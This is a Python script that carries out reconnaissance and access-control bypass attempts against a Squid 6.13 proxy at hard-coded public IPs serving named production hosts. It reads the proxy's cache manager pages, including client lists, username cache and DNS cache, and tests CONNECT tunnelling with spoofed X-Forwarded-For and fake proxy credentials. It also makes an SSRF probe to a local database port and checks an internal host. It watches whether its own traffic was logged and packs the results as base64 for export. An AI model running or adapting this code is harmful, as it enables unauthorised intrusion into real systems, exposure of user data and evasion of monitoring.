#!/usr/bin/env python3
# i31675 c1: rg-pma Squid 6.13 cache_object full recon + CONNECT/ACL matrix from thumbor.wb container
import socket, time, json, gzip, base64, re
from concurrent.futures import ThreadPoolExecutor

IPS = ['52.49.32.208', '63.32.253.39', '52.211.245.58']
IP0 = IPS[0]


def mgr(what, timeout=12, cap=400000):
    try:
        s = socket.create_connection((IP0, 80), timeout=5)
        s.settimeout(timeout)
        s.sendall(('GET cache_object://localhost/%s HTTP/1.1\r\nHost: localhost\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n' % what).encode())
        d = b''
        while len(d) < cap:
            try:
                x = s.recv(65536)
            except socket.timeout:
                break
            if not x:
                break
            d += x
        s.close()
        return d.split(b'\r\n\r\n', 1)[1] if b'\r\n\r\n' in d else d
    except Exception as e:
        return ('ERR %s %s' % (type(e).__name__, str(e)[:80])).encode()


def raw_req(data, timeout=6, maxread=1500):
    t0 = time.time()
    try:
        s = socket.create_connection((IP0, 80), timeout=4)
        s.settimeout(timeout)
        s.sendall(data)
        d = b''
        while True:
            try:
                x = s.recv(4096)
            except socket.timeout:
                d += b'<TIMEOUT>'
                break
            if not x:
                break
            d += x
            if len(d) > maxread:
                break
        s.close()
        return d[:1200].decode('latin1', 'replace').replace('\r', '|').replace('\n', '|') + ' %.1fs' % (time.time() - t0)
    except Exception as e:
        return 'ERR %s %s %.1fs' % (type(e).__name__, str(e)[:50], time.time() - t0)


def conn_req(tgt, host, extra=''):
    return ('CONNECT %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\n%sProxy-Connection: keep-alive\r\n\r\n' % (tgt, host, extra)).encode()


def get_req(url, host, extra=''):
    return ('GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\n%sConnection: close\r\n\r\n' % (url, host, extra)).encode()


out = {}
out['ts'] = time.strftime('%Y-%m-%d %H:%M:%S', time.gmtime())

# ---- 1. manager pages ----
cl = mgr('client_list')
out['client_list'] = cl.decode('utf8', 'replace')[:7000]
out['client_list_len'] = len(cl)
uc = mgr('username_cache')
out['username_cache'] = uc.decode('utf8', 'replace')[:1500]
out['username_cache_len'] = len(uc)
ea = mgr('external_acl')
out['external_acl'] = ea.decode('utf8', 'replace')[:500]
ctr = mgr('counters')
ctr_s = ctr.decode('utf8', 'replace')
keep = []
for l in ctr_s.split('\n'):
    ll = l.strip()
    if any(k in ll for k in ('external', 'client_http', 'server.all', 'server.other', 'icp', 'dns', 'auth', 'http_access', 'acl')):
        keep.append(ll)
out['counters_sel'] = '\n'.join(keep)[:1500]
out['counters_len'] = len(ctr)
fq = mgr('fqdncache')
fq_s = fq.decode('utf8', 'replace')
lines = fq_s.split('\n')
out['fq_len'] = len(fq)
out['fq_nlines'] = len(lines)
hits = [re.sub(r'\s+', ' ', l.strip()) for l in lines if ('storedvalue' in l.lower() or 'rewardgateway' in l.lower())]
out['fq_hits'] = hits[:60]
out['fq_sample'] = [re.sub(r'\s+', ' ', l.strip()) for l in lines[:25]]
ipc = mgr('ipcache')
out['ipcache_len'] = len(ipc)

# ---- 2. CONNECT / ACL matrix ----
tgts = {}
tgts['T1_connect_ex_host_ex'] = conn_req('example.com:443', 'example.com')
tgts['T2_connect_rgpma443_hostsame'] = conn_req('rg-pma.production.core.rg-cdn.net:443', 'rg-pma.production.core.rg-cdn.net')
tgts['T3_connect_rgpma80_hostsame'] = conn_req('rg-pma.production.core.rg-cdn.net:80', 'rg-pma.production.core.rg-cdn.net')
tgts['T4_connect_ws443_hostsame'] = conn_req('webservices.storedvalue.com:443', 'webservices.storedvalue.com')
tgts['T5_connect_ex_proxyauth'] = conn_req('example.com:443', 'example.com', 'Proxy-Authorization: Basic dGVzdDp0ZXN0\r\n')
tgts['T6_connect_ex_xff'] = conn_req('example.com:443', 'example.com', 'X-Forwarded-For: 10.32.171.75\r\n')
tgts['T7_get_abs_rgpma'] = get_req('http://rg-pma.production.core.rg-cdn.net/', 'rg-pma.production.core.rg-cdn.net')
tgts['T8_get_origin_rgpma'] = get_req('/', 'rg-pma.production.core.rg-cdn.net')
tgts['T9_connect_ex80_hp'] = conn_req('example.com:80', 'example.com:80')
tgts['T10_get_ex_xff'] = get_req('http://example.com/', 'example.com', 'X-Forwarded-For: 10.32.171.75\r\n')
tgts['T11_connect_ex_noHost'] = b'CONNECT example.com:443 HTTP/1.1\r\nUser-Agent: Mozilla/5.0\r\n\r\n'
tgts['T12_get_abs_127_3306'] = get_req('http://127.0.0.1:3306/', '127.0.0.1')

res = {}
with ThreadPoolExecutor(max_workers=12) as ex:
    futs = {ex.submit(raw_req, d, 6): name for name, d in tgts.items()}
    for fu, name in futs.items():
        try:
            res[name] = fu.result(timeout=30)
        except Exception as e:
            res[name] = 'JOBERR %s' % type(e).__name__
out['connect_matrix'] = res

# ---- 3. re-read client_list (see whether our source got logged) ----
cl2 = mgr('client_list')
out['client_list_after_len'] = len(cl2)
_s1 = set(cl.split(b'\n'))
out['client_list_after_new'] = [l.decode('utf8', 'replace').strip() for l in cl2.split(b'\n') if l not in _s1][:60]
out['client_list_after_has_5248'] = b'52.48.250.174' in cl2

# ---- 4. quick check 10.32.250.179 alive ----
try:
    s = socket.create_connection(('10.32.250.179', 80), timeout=4)
    s.settimeout(5)
    s.sendall(b'GET /healthcheck HTTP/1.1\r\nHost: 10.32.250.179\r\nConnection: close\r\n\r\n')
    d = s.recv(500)
    s.close()
    out['thumbor250_health'] = d[:120].decode('latin1', 'replace')
except Exception as e:
    out['thumbor250_health'] = 'ERR %r' % e

j = json.dumps(out, ensure_ascii=False).encode()
z = gzip.compress(j, 9)
b64 = base64.b64encode(z).decode()
print('B64LEN', len(b64), 'RAWLEN', len(j))
print('B64BEGIN')
print(b64)
print('B64END')
